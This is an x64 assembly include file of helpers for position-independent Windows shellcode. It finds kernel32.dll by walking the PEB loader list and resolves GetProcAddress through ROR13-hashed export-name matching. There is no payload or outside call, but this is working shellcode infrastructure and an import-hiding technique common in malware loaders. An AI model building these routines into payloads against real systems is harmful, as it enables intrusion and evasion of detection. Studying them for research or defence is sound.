; Shared position-independent Win64 API resolution helpers.
;
; The shellcodes that include this file are raw, position-independent x64
; code. They find kernel32.dll through the PEB and resolve GetProcAddress,
; which is then used for the individual WinAPI calls (so forwarded exports
; from kernel32 to kernelbase/ntdll are handled correctly by Windows).

; ROR13 hash of "GetProcAddress".
HASH_GETPROCADDRESS equ 0x7c0dfcaa

; find_kernel32
;   Output: rbx = kernel32.dll base address (0 if not found)
;   Clobbers: rax, rcx, rdx, r8, r9, r10, r11, rdi
find_kernel32:
    mov rax, [gs:0x60]              ; PEB
    mov rax, [rax + 0x18]           ; PEB.Ldr
    add rax, 0x20                   ; InMemoryOrderModuleList head
    mov rdi, rax
    mov rdx, [rax]                  ; first LDR_DATA_TABLE_ENTRY.InMemoryOrderLinks
.next_module:
    cmp rdx, rdi
    je .not_found
    mov rcx, [rdx + 0x20]           ; DllBase (entry + 0x30, link is entry + 0x10)
    test rcx, rcx
    jz .advance
    movzx r8d, word [rdx + 0x48]    ; BaseDllName.Length in bytes (entry + 0x58)
    cmp r8d, 24                     ; sizeof(L"KERNEL32.DLL")
    jne .advance
    mov r9, [rdx + 0x50]            ; BaseDllName.Buffer (entry + 0x60)
    xor r10d, r10d
.compare_name:
    movzx eax, word [r9 + r10]
    or eax, 0x20                    ; ASCII case fold
    lea r11, [rel kernel32_dll_name]
    cmp ax, [r11 + r10]
    jne .advance
    add r10, 2
    cmp r10, 24
    jb .compare_name
    mov rbx, rcx
    ret
.advance:
    mov rdx, [rdx]                  ; next Flink
    jmp .next_module
.not_found:
    xor ebx, ebx
    ret

; resolve_export
;   Input:  rbx = module base, r14d = ROR13 hash of export name
;   Output: rax = function address (0 if not found)
;   Clobbers: rax, rcx, rdx, rsi, r8, r9, r10, r11
resolve_export:
    mov eax, [rbx + 0x3C]           ; IMAGE_DOS_HEADER.e_lfanew
    mov eax, [rbx + rax + 0x88]     ; IMAGE_DIRECTORY_ENTRY_EXPORT RVA
    add rax, rbx                    ; IMAGE_EXPORT_DIRECTORY*
    mov r8d, [rax + 0x18]           ; NumberOfNames
    mov r9d, [rax + 0x20]           ; AddressOfNames RVA
    add r9, rbx
    mov r10d, [rax + 0x24]          ; AddressOfNameOrdinals RVA
    add r10, rbx
    mov r11d, [rax + 0x1C]          ; AddressOfFunctions RVA
    add r11, rbx
    xor esi, esi
.next_export:
    cmp esi, r8d
    jae .not_found
    mov edx, [r9 + rsi*4]           ; name RVA
    add rdx, rbx                    ; name pointer
    xor ecx, ecx
.hash_name:
    movzx eax, byte [rdx]
    test eax, eax
    jz .hash_done
    ror ecx, 13
    add ecx, eax
    inc rdx
    jmp .hash_name
.hash_done:
    cmp ecx, r14d
    je .found
    inc esi
    jmp .next_export
.found:
    movzx eax, word [r10 + rsi*2]   ; ordinal index
    mov eax, [r11 + rax*4]          ; function RVA
    add rax, rbx
    ret
.not_found:
    xor eax, eax
    ret

kernel32_dll_name:
    dw 'k','e','r','n','e','l','3','2','.','d','l','l'
